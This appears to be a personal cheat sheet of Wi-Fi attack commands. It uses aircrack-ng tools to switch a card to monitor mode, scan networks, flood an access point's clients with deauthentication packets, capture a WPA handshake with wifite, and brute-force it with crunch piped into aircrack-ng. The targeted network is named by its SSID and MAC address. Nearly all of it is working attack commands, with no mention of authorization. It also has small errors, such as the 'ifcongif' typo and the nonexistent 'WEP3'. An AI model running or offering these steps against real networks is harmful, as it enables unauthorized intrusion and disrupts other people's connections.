Turn the wireless card into monitor mode <br />
`ifcongif wlan0 down` <br />
`iwconfig wlan0 mode monitor` <br />
`ifconfig wlan0 up` <br />

Check the status <br />
`airmon-ng check wlan0` <br />
As a result of this command, if there are processes shown that can interfere and cause issues, you need to kill them by using their process ID. TODO: check if this is really necessary? <br />

Check the wireless networks around <br />
`airodump-ng wlan0` <br />

Perform monitoring on a specific wireless network <br />
`airodump-ng -c <channel#> -w <OutputFilename> --bssid <MACAddress> wlan0` <br />

Deauthenticate all host from a particular wireless access point (AP) <br />
`aireplay-ng -0 0 -a <MACAddress> wlan0` <br /> <br />


https://superuser.com/questions/1376156/aircrack-ng-cant-read-file-or-crunchs-standard-output-fedora <br />
$ airodump-ng <wireless-interface>  <br />
$ airodump-ng -c <channel> --bssid <mac:address> -w <name-for-new-file> <wireless-interface>  <br />
$ crunch <options> | aircrack-ng -w <file.cap> - --bssid <mac:address>  <br /><br />

## Another method by using a combination of **wifite, crunch and aircrack-ng**
Capture the handshake of wifi connection with WEP3 encryption <br />
`wifite --kill` <br /><br />
 The output of the program will generate a folder with name **./hs** Inside this folder there is a file with extention **handshake-{SSID}-{MAC}.cap** Use this file to generate the brute force attack against it.<br /><br />
Generate using Crunch all possible permutations with leght of 10 characters, by using all digits from 0-9 and pass the output to Aircrack-NG to try it to decrypt the package. <br /> 
`crunch 10 10 -t %%%%%%%%%% 0123456789 | aircrack-ng -w - ./hs/handshake_AltonaSoft24GHz_B8-69-F4-84-53-BA_2023-11-05T16-47-39.cap --bssid B8:69:F4:84:53:BA
`






